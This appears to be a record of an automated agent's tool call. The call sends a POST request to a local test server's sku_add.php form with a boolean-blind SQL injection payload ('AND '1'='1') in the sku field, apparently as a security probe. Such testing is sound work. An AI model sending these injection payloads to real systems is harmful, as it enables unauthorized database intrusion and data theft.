# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 or 302 returned; compare response after boolean blind payload","directly_call_identifier":"sku_add_sqli_boolean_blind_sku_true","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"sku=test' AND '1'='1\u0026name=test\u0026description=test","content-type":"application/x-www-form-urlencoded","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

